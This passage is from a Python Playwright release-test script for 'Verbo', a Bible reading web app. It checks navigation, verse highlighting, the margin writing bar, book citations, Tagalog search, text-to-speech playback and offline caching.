 p.locator('.mpall',has_text='2 of 6 steps').click();p.locator('.pg-title:visible',has_text='Memory verses').wait_for();p.locator('.mml .mmsp[aria-label^="2 of 6"]').wait_for()
 print('Titles in the Bible’s own language, and a memory verse in another Bible',flush=True);c.close()
 # the open tab goes to the top, filter rows have arrows, and names are found as the Filipino Bibles spell them
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block',reduced_motion='reduce');p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqtab').first.wait_for()
 tab=lambda n:p.locator('.navb',has_text=n).click();at="(y=>y)([...document.querySelectorAll('.vb>.scroll:not(.rinf)')].find(e=>e.offsetHeight).scrollTop)"
 tab('Library');p.locator('.cw[data-r="1"] .tbarr.r').wait_for();p.locator('.cw .tbarr.r').click();p.locator('.cw[data-l="1"] .tbarr.l').wait_for()
 p.mouse.move(200,420);p.mouse.wheel(0,700);p.wait_for_function(at+'>300');p.wait_for_timeout(600);tab('Home');p.wait_for_timeout(600);tab('Library');p.wait_for_function(at+'>300');p.wait_for_timeout(500);tab('Library');p.wait_for_function(at+'===0')
 tab('Search');p.locator('input:visible').first.fill('Josue');p.keyboard.press('Enter');p.locator('.gsbest',has_text='Son of Nun').wait_for()
 print('Tabs go to the top, filter arrows, and names in Filipino Bibles',flush=True);c.close()
 # the verse or verses that were opened are marked, with the searched words, until the text is tapped
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block',reduced_motion='reduce');p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqtab').first.wait_for()
 tab=lambda n:p.locator('.navb',has_text=n).click();mk=lambda:p.locator('.verse.vmk').evaluate_all('l=>l.map(e=>e.dataset.v)')
 tab('Search');p.locator('input:visible').first.fill('Philippians 4:6-7');p.keyboard.press('Enter');p.locator('.pill.pri:visible',has_text='Read').first.click();p.locator('.verse.vmk.e[data-v="7"]').wait_for();assert mk()==['6','7'],mk()
 p.wait_for_timeout(4200);assert mk()==['6','7'],mk();p.mouse.click(*p.evaluate("(()=>{const e=[...document.querySelectorAll('.rscroll .verse[data-v]')].find(e=>{const q=e.getBoundingClientRect();return !['6','7'].includes(e.dataset.v)&&q.top>80&&q.bottom<740}),q=e.getBoundingClientRect();return [q.left+60,q.top+14]})()"));p.locator('.verse.vmk').first.wait_for(state='detached');p.keyboard.press('Escape')
 tab('Search');p.locator('input:visible').first.fill('angels to Abraham');p.keyboard.press('Enter');p.get_by_text(re.compile('^Luke 16:22')).first.click();p.locator('.lka',has_text='Open').click();p.locator('.verse.vmk[data-v="22"]').wait_for()
 p.wait_for_function("(h=>h&&[...h].map(r=>r.toString()).join('|')==='angels to Abraham')(CSS.highlights.get('vb-vm'))")
 print('The opened verses are marked until the text is tapped',flush=True);c.close()
 # the writing bar on wide screens: a pencil, its thickness, the side it stands on, and an emoji, all kept
 c=b.new_context(viewport={'width':1024,'height':768},service_workers='block',reduced_motion='reduce');p=c.new_page();p.set_default_timeout(12000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqtab').first.wait_for()
 def margins():
  p.locator('.navb',has_text='Read').click();p.get_by_role('button',name='Reading options').click();p.get_by_role('radio',name=re.compile('^Margins')).click();p.locator('.mb-pg .mb-l.v').first.wait_for()
 margins();p.get_by_text('Start writing').click();p.locator('.mb-wp').nth(3).click();p.locator('.mb-wp').nth(3).click();p.locator('.mb-pw input').evaluate("e=>{e.value=70;e.dispatchEvent(new Event('input'))}");assert 'Pencil' in p.locator('.mb-wp').nth(3).get_attribute('aria-label');p.keyboard.press('Escape')
 m=p.locator('.mb-mg:visible').first.bounding_box();p.mouse.move(m['x']+14,200);p.mouse.down();p.mouse.move(m['x']+70,230,steps=8);p.mouse.up();p.locator('.mb-ov path[stroke^="url(#mbg"]').wait_for(state='attached')
 p.locator('.mb-wt[aria-label="Emoji"]').click();p.locator('.emo-f input').fill('bible');p.locator('.emo-c').first.click();p.locator('.mb-tn.emo').wait_for()
 g=p.locator('.mb-wt.grip').bounding_box();p.mouse.move(g['x']+15,g['y']+20);p.mouse.down();p.mouse.move(300,300,steps=4);p.mouse.move(15,380,steps=4);p.mouse.up();p.locator('.mb.el').wait_for();p.wait_for_timeout(900)
 thick=p.locator('.mb-wp').nth(3).get_attribute('aria-label');p.locator('.mb-ib').first.click();p.locator('.mb').wait_for(state='detached');p.reload(wait_until='domcontentloaded');p.locator('.navb').first.wait_for();margins();p.locator('.mb.el .mb-tn.emo').wait_for();p.locator('.mb-ov path[stroke^="url(#mbg"]').wait_for(state='attached');assert p.locator('.mb-wp').nth(3).get_attribute('aria-label')==thick
 print('Writing bar: pencil, thickness, side and emoji are kept',flush=True);c.close()
 # a book passage goes with the verse it cites, also when a heading touches the verse number in the page ("27:23Every")
 c=b.new_context(viewport={'width':390,'height':844},service_workers='block',reduced_motion='reduce');p=c.new_page();p.set_default_timeout(20000);p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded');p.locator('.hqtab').first.wait_for()
 p.locator('.navb',has_text='Library').click();p.get_by_role('button',name='New',exact=True).last.click();p.locator('.vri').filter(has_text='Add a file').click()
 p.locator('#vb-in-doc').set_input_files(str(ROOT/'data/books/morning-and-evening.epub'));p.get_by_text(re.compile('was added')).first.wait_for(timeout=60000)
 for v,want in ((17,0),(23,1)):
  p.locator('.navb',has_text='Search').click();p.locator('input:visible').first.fill('Proverbs 27:%d'%v);p.keyboard.press('Enter');p.get_by_role('button',name='Study',exact=True).first.click();p.locator('.sheet .tabbar .tab',has_text='Library').click()
  p.locator('.sheet .muted' if want else '.sheet').filter(has_text='Passages in your books' if want else 'No book in your library cites Proverbs 27:17').first.wait_for();assert p.locator('.sheet button:has(.clip2)').count()==want,v
  if want:
   p.locator('.sheet button:has(.clip2)').click();p.locator('.pvq').wait_for();t=p.locator('.pvq').inner_text();assert p.locator('.pvq mark').inner_text()=='Proverbs 27:23';assert 'lamentation.\nEvening\n' in t and '27:23\nEvery wise' in t,t
  else:p.keyboard.press('Escape')
 print('Book passages go with the verse they cite, one paragraph to a line',flush=True);c.close()
 # Links in the commentaries (v363): a verse that doesn't exist is put right, or left as plain words. Tagalog search reads all of both Bibles. A sense of a word has its own part of speech.
 c,p=init(b);p.evaluate("__vbApp.openComm('bar','Luke',15,25)");w=p.locator('#ur-scroll a.uref',has_text='Jud 11:34').first;w.wait_for(timeout=60000);assert w.get_attribute('data-ref')=='Judges 11:34',w.get_attribute('data-ref')
 p.evaluate("__vbApp.openComm('mhc','Romans',12,1)");w=p.locator('#ur-scroll .nolk',has_text='xiv. 34').first;w.wait_for(state='attached',timeout=60000);assert not w.locator('a').count() and not p.locator('#ur-scroll a[data-ref="John 14:34"]').count();c.close()
 c,p=init(b);p.evaluate("()=>{const a=__vbApp;a.setState({ver:'ADB',tab:'search',stack:[],overlay:null})}");p.locator('input:visible').first.fill('pastol');p.keyboard.press('Enter');p.locator('.gsctl button',has_text='ASD').filter(has_text='75').first.wait_for(timeout=90000)
 p.evaluate("__vbApp.xWordOpen('H0310A')");p.wait_for_function("__vbApp.state.lk&&/Strong/.test(__vbApp.lkView().lkSub||'')",timeout=60000)
 for k,z in (('H0310B','Hebrew adverb'),('H3227B','Hebrew noun'),('G3131','Hebrew noun'),('G0026','Greek noun')):
  t=p.evaluate("k=>{__vbApp.xWordOpen(k);return __vbApp.lkView().lkSub}",k);assert z in t,(k,t)
 print('Commentary links, Tagalog search and parts of speech',flush=True);c.close()
 # Ang Salita ng Diyos: the chapters built into the app say what the Bible's own file says, without the passages of the next title (v364)
 c,p=init(b);p.evaluate("()=>{__vbApp.setState({ver:'ASD'});__vbApp.openPassage('John',18,14)}");w=p.locator('.rscroll .verse[data-v="14"]',has_text='sambayanan').first;w.wait_for(timeout=60000);t=w.inner_text();assert 'buong sambayanan.' in t and 'Mat.' not in t,t;assert not p.locator('.rscroll .verse',has_text='(Mat. ').count()
 print('Ang Salita ng Diyos, John 18',flush=True);c.close()
 # Listening (v365): the sound stays in its chapter when the reader scrolls on, joins the page again, and goes along when a chapter is opened. The step to the verse before skips one the BSB leaves out
 c,p=init(b);p.evaluate("()=>{window.__said=[];const P=SpeechSynthesis.prototype;P.getVoices=()=>[];P.cancel=()=>{};P.speak=u=>{__said.push(u.text);window.__u=u};const a=__vbApp;a.openPassage('John',3,30);a.setState({auSrc:'tts',overlay:null})}");p.wait_for_function("__vbApp.state.ch===3&&document.querySelector('.rscroll [data-v=\"36\"]')");p.wait_for_timeout(700)
 p.evaluate("__vbApp.setState({playing:true,playV:34})");p.wait_for_function("__said.length===1");p.mouse.move(200,420)
 for _ in range(40): # until the title of chapter 4 is near the top
  y=p.evaluate("(document.querySelector('.rscroll [data-chh=\"John 4\"]')||document.body).getBoundingClientRect().top")
  if 0<y<120 or p.evaluate("__vbApp.state.ch")==4: break
  p.mouse.wheel(0,min(300,max(40,y-60)) if y>0 else 200);p.wait_for_timeout(150)
 p.wait_for_function("__vbApp.state.ch===4&&!__vbApp._infKeep");p.wait_for_timeout(900);assert p.evaluate("[__said.length,__vbApp.state.playing,__vbApp.state.playV,__vbApp.auS().ch]")==[1,True,34,3];p.locator('.rplay',has_text='John 3:34').first.wait_for()
 p.evaluate("__u.onend()");p.wait_for_function("__said.length===2");assert p.evaluate("__said[1]===__vbApp.auVerses()[34]&&__vbApp.state.ch===4")
 p.evaluate("__u.onend()");p.wait_for_function("__said.length===3");p.evaluate("__u.onend()");p.wait_for_function("__said.length===4&&!__vbApp.state.auAt&&__vbApp.state.playV===1&&__vbApp.state.ch===4") # the sound reaches the chapter that is open
 p.evaluate("__vbApp.openPassage('John',5,3)");p.wait_for_function("__vbApp.state.ch===5&&__said.length===5&&__vbApp.auS().ch===5");p.evaluate("__vbApp.setState({playing:false})")
 p.evaluate("__vbApp.openPassage('Matthew',17,20)");p.wait_for_function("__vbApp.state.ch===17&&__vbApp.auVerses().length===27");T=json.loads((ROOT/'data/audio/h39.json').read_text())['17']
 assert p.evaluate("T=>{const a=__vbApp;a.setState({auSrc:null});a._auT=T;const at=v=>{a.state.playV=v;return a};return [at(22).auBeside(-1),at(20).auBeside(1),at(1).auBeside(-1),at(27).auBeside(1),at(5).auBeside(1)]}",T)==[20,22,1,27,6]
 print('Listening while reading on',flush=True);c.close()
 # chrome only: the testing tool can't do this in Safari's engine
 # "Ready offline" has to be true: lost files are noticed at once, and saved again by themselves when the internet is back.
 c=b.new_context(viewport={'width':390,'height':844},service_workers='allow');p=c.new_page();p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.add_init_script("localStorage.setItem('verbo-welcomed','1');");p.goto(URL,wait_until='domcontentloaded')
 ready="localStorage.getItem('verbo-offready')==='1'";p.wait_for_function(ready,timeout=120000)
 lose="""async re=>{let n=0;for(const k of await caches.keys()){const c=await caches.open(k);for(const r of await c.keys())if(new RegExp(re).test(r.url)){await c.delete(r);n++}}return n}"""
 have="""async re=>{let n=0;for(const k of await caches.keys())for(const r of await (await caches.open(k)).keys())if(new RegExp(re).test(r.url))n++;return n}"""
 part=p.locator('.okpill:visible',has_text='Partly offline')
 # else Verbo mends itself from the browser's own copy, also without internet (v360). A connection left open here keeps the worker offline later on
 def forget(): q=c.new_cdp_session(p);q.send('Network.clearBrowserCache');q.detach()
 assert p.evaluate(lose,'/data/bsb/')==66;forget();c.set_offline(True)
 p.reload(wait_until='domcontentloaded');part.wait_for(timeout=15000)
 c.set_offline(False);p.wait_for_function(ready,timeout=30000);part.wait_for(state='hidden');assert p.evaluate(have,'/data/bsb/')==66
 fonts=p.evaluate(lose,'woff2');assert fonts>30,fonts;p.wait_for_timeout(3200)
 p.get_by_role('button',name='Open menu').first.click();p.get_by_role('button',name='Offline and backup').click();p.locator('.offst',has_text='Ready offline').wait_for()
 p.wait_for_timeout(4000);got=p.evaluate(have,'woff2');assert got==fonts,(got,fonts)
 # a font that is gone with no internet: not ready, and it says what is missing
 p.go_back();p.evaluate(lose,'woff2');forget();c.set_offline(True);p.reload(wait_until='domcontentloaded');part.wait_for(timeout=15000);part.click();p.locator('.offss',has_text='The Bible opens and reads without internet').filter(has_text='some fonts').wait_for()
 print('Ready offline: lost files noticed, and saved again when the internet is back',flush=True);c.close()
 # chrome only ends
 # == part 0
 finish(b)
print('All browser release checks passed',flush=True)
